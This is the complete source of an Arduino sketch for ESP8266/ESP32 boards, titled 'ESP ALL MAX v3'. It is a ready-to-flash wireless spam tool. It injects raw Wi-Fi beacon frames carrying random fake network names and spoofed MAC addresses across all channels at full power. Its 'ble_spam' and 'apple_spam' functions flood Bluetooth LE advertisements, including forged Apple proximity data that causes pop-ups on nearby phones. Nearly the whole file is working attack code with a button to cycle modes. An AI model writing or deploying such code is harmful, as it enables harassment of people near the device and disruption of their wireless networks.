//CR-VANTERION
#if defined(ESP8266) || defined(ESP8285)
  #include <ESP8266WiFi.h>
  extern "C" {
    #include "user_interface.h"
  }
  #define BOARD_TYPE "ESP8266/ESP8285"
  #define HAS_WIFI 1
  #define HAS_BLE 0
  #define DEFAULT_LED_PIN 2
  #define HAS_TASK_WDT 0
#elif defined(ESP32)
  #if defined(CONFIG_IDF_TARGET_ESP32P4)
    #define BOARD_TYPE "ESP32-P4 (no radio)"
    #define HAS_WIFI 0
    #define HAS_BLE 0
    #define DEFAULT_LED_PIN 2
    #define HAS_TASK_WDT 1
  #elif defined(CONFIG_IDF_TARGET_ESP32H2) || defined(CONFIG_IDF_TARGET_ESP32H4)
    #include <BLEDevice.h>
    #include <BLEAdvertising.h>
    #include <esp_gap_ble_api.h>
    #include <esp_task_wdt.h>
    #include <esp_heap_caps.h>
    #include <esp_arduino_version.h>
    #if defined(CONFIG_IDF_TARGET_ESP32H4)
      #define BOARD_TYPE "ESP32-H4"
    #else
      #define BOARD_TYPE "ESP32-H2"
    #endif
    #define HAS_WIFI 0
    #define HAS_BLE 1
    #define DEFAULT_LED_PIN 8
    #define HAS_TASK_WDT 1
  #elif defined(CONFIG_IDF_TARGET_ESP32S2)
    #include <WiFi.h>
    #include <esp_wifi.h>
    #include <esp_task_wdt.h>
    #include <esp_heap_caps.h>
    #include <esp_arduino_version.h>
    #define BOARD_TYPE "ESP32-S2 (WiFi only)"
    #define HAS_WIFI 1
    #define HAS_BLE 0
    #define DEFAULT_LED_PIN 15
    #define HAS_TASK_WDT 1
  #elif defined(CONFIG_IDF_TARGET_ESP32C2)
    #include <WiFi.h>
    #include <esp_wifi.h>
    #include <esp_task_wdt.h>
    #include <esp_heap_caps.h>
    #include <esp_arduino_version.h>
    #define BOARD_TYPE "ESP32-C2 (WiFi only)"
    #define HAS_WIFI 1
    #define HAS_BLE 0
    #define DEFAULT_LED_PIN 8
    #define HAS_TASK_WDT 1
  #else
    #include <WiFi.h>
    #include <esp_wifi.h>
    #include <esp_coexist.h>
    #include <esp_task_wdt.h>
    #include <esp_heap_caps.h>
    #include <esp_arduino_version.h>
    #include <BLEDevice.h>
    #include <BLEAdvertising.h>
    #include <esp_gap_ble_api.h>
    #define HAS_WIFI 1
    #define HAS_BLE 1
    #define HAS_TASK_WDT 1
    #if defined(CONFIG_IDF_TARGET_ESP32S3)
      #define BOARD_TYPE "ESP32-S3"
      #define DEFAULT_LED_PIN 48
    #elif defined(CONFIG_IDF_TARGET_ESP32C3)
      #define BOARD_TYPE "ESP32-C3"
      #define DEFAULT_LED_PIN 8
    #elif defined(CONFIG_IDF_TARGET_ESP32C5)
      #define BOARD_TYPE "ESP32-C5"
      #define DEFAULT_LED_PIN 8
    #elif defined(CONFIG_IDF_TARGET_ESP32C6)
      #define BOARD_TYPE "ESP32-C6"
      #define DEFAULT_LED_PIN 8
    #elif defined(CONFIG_IDF_TARGET_ESP32C61)
      #define BOARD_TYPE "ESP32-C61"
      #define DEFAULT_LED_PIN 8
    #else
      #define BOARD_TYPE "ESP32/PICO"
      #define DEFAULT_LED_PIN 2
    #endif
  #endif
#endif

#define LED_PIN DEFAULT_LED_PIN
#define BOOT_BTN_PIN 0
#define TX_POWER 80
#define WDT_TIMEOUT 30
#define HEAP_CHECK_MS 5000
#define DEBOUNCE_MS 300
#define MAX_SSID_LEN 32

int BEACON_INTERVAL_MS = 1;
int CHANNEL_HOP_MS = 50;
int SSID_PER_LOOP = 30;
int BLE_PER_LOOP = 10;
int BLE_INTERVAL_MS = 30;

uint8_t beacon[128] = {
  0x80, 0x00, 0x00, 0x00,
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
  0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x64, 0x00,
  0x01, 0x04,
  0x00, 0x00,
};

int current_channel = 1;
unsigned long last_hop = 0;
unsigned long last_beacon = 0;
unsigned long last_ble = 0;
unsigned long last_heap_check = 0;
unsigned long boot_time = 0;
unsigned long packets_sent = 0;
unsigned long ble_sent = 0;
unsigned long fail_count = 0;
unsigned long last_btn = 0;
bool ble_ok = false;
bool running = true;
int mode = 0;

#if HAS_BLE
BLEAdvertising* pAdvertising = nullptr;
String mfg_str_cache;
#endif
//ตั้งคำได้ตรงนี้
const char* const words_en[] = {
  "Free", "WiFi", "markrober", "hacker", "cyber",
  "attack", "Link", "lol", "Zone", "Hub",
  "CCTV", "Printer", "iPhone", "Samsung", "Xiaomi",
  "Android", "HUAWEI", "OPPO", "Vivo", "Realme",
  "NETGEAR", "TP-LINK", "D-Link", "Asus", "Linksys",
};
const int word_count = 25;
const char charset[] = "abcdefghijklmnopqrstuvwxyz0123456789";
//ตั้งได้
const char* const ble_prefix[] = {
  "cyber", "moon", "Galaxy", "Mi Band",
  "Smart Watch", "Speaker", "TV", "Car",
  "Headphone", "Mouse", "Keyboard", "Unknown",
};

char ssid_buf[64];
char ble_name_buf[32];
uint8_t mfg_buf[29];

uint32_t fast_rand_state = 123456789;
inline uint32_t fast_rand() {
  fast_rand_state ^= fast_rand_state << 13;
  fast_rand_state ^= fast_rand_state >> 17;
  fast_rand_state ^= fast_rand_state << 5;
  return fast_rand_state;
}

uint32_t getHeapFragmentation() {
#if defined(ESP8266)
  return 0;
#elif HAS_WIFI || HAS_BLE
  uint32_t free_heap = ESP.getFreeHeap();
  uint32_t largest = heap_caps_get_largest_free_block(MALLOC_CAP_8BIT);
  if (free_heap == 0 || largest == 0) return 0;
  return 100 - (largest * 100 / free_heap);
#else
  return 0;
#endif
}

inline void generate_ssid() {
  int idx = fast_rand() % word_count;
  int wlen = strlen(words_en[idx]);
  if (wlen + 4 > 32) wlen = 28;
  memcpy(ssid_buf, words_en[idx], wlen);
  for (int i = 0; i < 4; i++) {
    ssid_buf[wlen + i] = charset[fast_rand() % 36];
  }
  ssid_buf[wlen + 4] = '\0';
}

inline void randomize_mac(uint8_t* frame, int offset) {
  uint32_t r = fast_rand();
  frame[offset] = (r & 0xFC) | 0x02;
  frame[offset + 1] = (r >> 8) & 0xFF;
  frame[offset + 2] = (r >> 16) & 0xFF;
  frame[offset + 3] = (r >> 24) & 0xFF;
  r = fast_rand();
  frame[offset + 4] = r & 0xFF;
  frame[offset + 5] = (r >> 8) & 0xFF;
}

inline void send_beacon(int ssid_len) {
#if defined(ESP8266)
  if (ssid_len > MAX_SSID_LEN) ssid_len = MAX_SSID_LEN;
  beacon[37] = ssid_len;
  memcpy(&beacon[38], ssid_buf, ssid_len);
  randomize_mac(beacon, 10);
  randomize_mac(beacon, 16);
  if (wifi_send_pkt_freedom(beacon, 38 + ssid_len, 0) == 0) {
    packets_sent++;
  } else {
    fail_count++;
  }
#elif HAS_WIFI
  if (ssid_len > MAX_SSID_LEN) ssid_len = MAX_SSID_LEN;
  beacon[37] = ssid_len;
  memcpy(&beacon[38], ssid_buf, ssid_len);
  randomize_mac(beacon, 10);
  randomize_mac(beacon, 16);
  esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_STA, beacon, 38 + ssid_len, false);
  if (ret == ESP_OK) {
    packets_sent++;
  } else {
    fail_count++;
  }
#endif
}

inline void hop_channel() {
#if defined(ESP8266)
  current_channel = (current_channel % 13) + 1;
  wifi_set_channel(current_channel);
#elif HAS_WIFI
  current_channel = (current_channel % 13) + 1;
  esp_wifi_set_channel(current_channel, WIFI_SECOND_CHAN_NONE);
#endif
}

#if HAS_BLE
void ble_spam() {
  if (!pAdvertising || !ble_ok) return;
  esp_bd_addr_t rand_mac;
  uint32_t r = fast_rand();
  rand_mac[0] = (r & 0xFC) | 0x02;
  for (int i = 1; i < 6; i++) rand_mac[i] = (fast_rand() >> (i * 4)) & 0xFF;
  esp_ble_gap_set_rand_addr(rand_mac);

  int idx = fast_rand() % 12;
  snprintf(ble_name_buf, sizeof(ble_name_buf), "%s-%04X", ble_prefix[idx], fast_rand() & 0xFFFF);

  BLEAdvertisementData adv;
  adv.setFlags(0x06);
  adv.setName(ble_name_buf);

  pAdvertising->setAdvertisementData(adv);
  pAdvertising->start();
  delay(3);
  pAdvertising->stop();
  ble_sent++;
}

void apple_spam() {
  if (!pAdvertising || !ble_ok) return;
  esp_bd_addr_t rand_mac;
  uint32_t r = fast_rand();
  rand_mac[0] = (r & 0xFC) | 0x02;
  for (int i = 1; i < 6; i++) rand_mac[i] = (fast_rand() >> (i * 4)) & 0xFF;
  esp_ble_gap_set_rand_addr(rand_mac);

  uint8_t types[] = {0x01, 0x02, 0x05, 0x07, 0x0E, 0x10, 0x12};
  uint8_t type = types[fast_rand() % 7];

  mfg_buf[0] = 0x4C;
  mfg_buf[1] = 0x00;
  mfg_buf[2] = type;
  mfg_buf[3] = (uint8_t)(fast_rand() & 0xFF);
  for (int i = 4; i < 29; i++) mfg_buf[i] = (uint8_t)(fast_rand() & 0xFF);

  BLEAdvertisementData adv;
  adv.setFlags(0x06);

  mfg_str_cache = "";
  mfg_str_cache.concat((const char*)mfg_buf, 29);
  adv.setManufacturerData(mfg_str_cache);

  pAdvertising->setAdvertisementData(adv);
  pAdvertising->start();
  delay(3);
  pAdvertising->stop();
  ble_sent++;
}
#endif

void check_stability() {
#if defined(ESP8266)
  return;
#elif HAS_TASK_WDT
  esp_task_wdt_reset();
  if (millis() - last_heap_check < HEAP_CHECK_MS) return;
  last_heap_check = millis();
  if (ESP.getFreeHeap() < 12000) {
    delay(500);
    ESP.restart();
  }
  if (getHeapFragmentation() > 80) {
    delay(500);
    ESP.restart();
  }
#endif
}

bool check_button() {
  if (digitalRead(BOOT_BTN_PIN) == LOW && millis() - last_btn > DEBOUNCE_MS) {
    last_btn = millis();
    return true;
  }
  return false;
}

void update_led() {
  static unsigned long last_blink = 0;
  static bool led_state = false;
  unsigned long interval;
  if (mode == 0) interval = 300;
  else if (mode == 1) interval = 3000;
  else if (mode == 2) interval = 500;
  else if (mode == 3) interval = 5000;
  else interval = 10000;
  if (!running || mode == 4) {
    digitalWrite(LED_PIN, LOW);
    return;
  }
  if (millis() - last_blink > interval) {
    last_blink = millis();
    led_state = !led_state;
    digitalWrite(LED_PIN, led_state ? HIGH : LOW);
  }
}

void setup() {
  Serial.begin(115200);
  delay(500);
  Serial.println("\n=== ESP ALL MAX v3 ===");
  Serial.print("Board: ");
  Serial.println(BOARD_TYPE);
  Serial.print("LED Pin: ");
  Serial.println(LED_PIN);
  Serial.print("HAS_WIFI: ");
  Serial.print(HAS_WIFI);
  Serial.print(" | HAS_BLE: ");
  Serial.println(HAS_BLE);

#if defined(ESP8266)
  randomSeed(millis());
  fast_rand_state = millis() ^ random(0x7FFFFFFF);
#elif defined(ESP32)
  fast_rand_state = millis() ^ esp_random();
#endif

  boot_time = millis();

  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, HIGH);
  pinMode(BOOT_BTN_PIN, INPUT_PULLUP);

#if !HAS_WIFI && !HAS_BLE
  Serial.println("ERROR: No radio available on this chip!");
  Serial.println("ESP32-P4 needs companion radio chip (ESP32-C6)");
  while (true) {
    digitalWrite(LED_PIN, HIGH);
    delay(100);
    digitalWrite(LED_PIN, LOW);
    delay(900);
  }
#endif

#if defined(ESP32) && HAS_TASK_WDT
  #if defined(ESP_ARDUINO_VERSION_MAJOR) && ESP_ARDUINO_VERSION_MAJOR >= 3
    esp_task_wdt_config_t twdt_config = {
      .timeout_ms = WDT_TIMEOUT * 1000,
      .idle_core_mask = 0,
      .trigger_panic = true,
    };
    esp_task_wdt_init(&twdt_config);
  #else
    esp_task_wdt_init(WDT_TIMEOUT, true);
  #endif
  esp_task_wdt_add(NULL);
#endif

#if HAS_BLE
  Serial.println("BLE init...");
  BLEDevice::init("ESP32");
  pAdvertising = BLEDevice::getAdvertising();
  if (pAdvertising) {
    pAdvertising->setMinInterval(0x20);
    pAdvertising->setMaxInterval(0x40);
    ble_ok = true;
    Serial.println("BLE OK");
  } else {
    ble_ok = false;
    Serial.println("BLE FAIL");
  }
  mfg_str_cache.reserve(29);
#else
  ble_ok = false;
  Serial.println("BLE not supported on this chip");
#endif

#if defined(ESP32) && HAS_WIFI && HAS_BLE
  esp_coex_preference_set(ESP_COEX_PREFER_BALANCE);
  Serial.println("Coex OK");
#endif

#if defined(ESP8266)
  wifi_set_opmode(STATION_MODE);
  wifi_promiscuous_enable(1);
  wifi_set_channel(1);
  Serial.println("WiFi (ESP8266) OK");
#elif HAS_WIFI
  Serial.println("WiFi init...");
  WiFi.mode(WIFI_MODE_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_ps(WIFI_PS_NONE);
  esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_max_tx_power(TX_POWER);
  Serial.println("WiFi OK (20 dBm)");
#else
  Serial.println("WiFi not supported on this chip");
#endif

  Serial.println("=== READY ===\n");
  mode = 0;
}

void loop() {
  check_stability();

  if (check_button()) {
    mode = (mode + 1) % 5;
#if !HAS_WIFI
    if (mode == 0) mode = 1;
    if (mode == 2) mode = 1;
#endif
#if !HAS_BLE
    if (mode == 1) mode = 0;
    if (mode == 2) mode = 0;
    if (mode == 3) mode = 4;
#endif
#if !HAS_WIFI && !HAS_BLE
    mode = 4;
#endif

    if (mode == 4) {
      running = false;
    } else {
      running = true;
#if HAS_WIFI
      if (mode == 0 || mode == 2) {
        #if defined(ESP8266)
          wifi_set_channel(1);
        #else
          esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);
        #endif
        current_channel = 1;
      }
#endif
    }
    Serial.printf("Mode: %d\n", mode);
  }

  update_led();

  if (!running || mode == 4) {
    delay(10);
    return;
  }

#if HAS_WIFI
  if ((mode == 0 || mode == 2) && millis() - last_hop > CHANNEL_HOP_MS) {
    last_hop = millis();
    hop_channel();
  }

  if ((mode == 0 || mode == 2) && millis() - last_beacon > BEACON_INTERVAL_MS) {
    last_beacon = millis();
    for (int i = 0; i < SSID_PER_LOOP; i++) {
      generate_ssid();
      send_beacon(strlen(ssid_buf));
    }
  }
#endif

#if HAS_BLE
  if ((mode == 1 || mode == 2) && ble_ok && millis() - last_ble > BLE_INTERVAL_MS) {
    last_ble = millis();
    for (int i = 0; i < BLE_PER_LOOP; i++) {
      if (mode == 2) {
        if (i % 2 == 0) ble_spam();
        else apple_spam();
      } else {
        ble_spam();
      }
    }
  }

  if (mode == 3 && ble_ok && millis() - last_ble > BLE_INTERVAL_MS) {
    last_ble = millis();
    for (int i = 0; i < BLE_PER_LOOP; i++) {
      apple_spam();
    }
  }
#endif

  static unsigned long last_stats = 0;
  if (millis() - last_stats > 5000) {
    last_stats = millis();
    unsigned long uptime = (millis() - boot_time) / 1000;
    const char* mode_names[] = {"WiFi", "BLE", "Both", "Apple", "STOP"};
    Serial.printf("[%s] %lus | WiFi:%lu (%lu/s) | BLE:%lu (%lu/s) | F:%lu | Heap:%u | Frag:%u%%\n",
                  mode_names[mode], uptime, packets_sent, packets_sent / (uptime + 1),
                  ble_sent, ble_sent / (uptime + 1),
                  fail_count, (unsigned int)ESP.getFreeHeap(), getHeapFragmentation());
  }
}
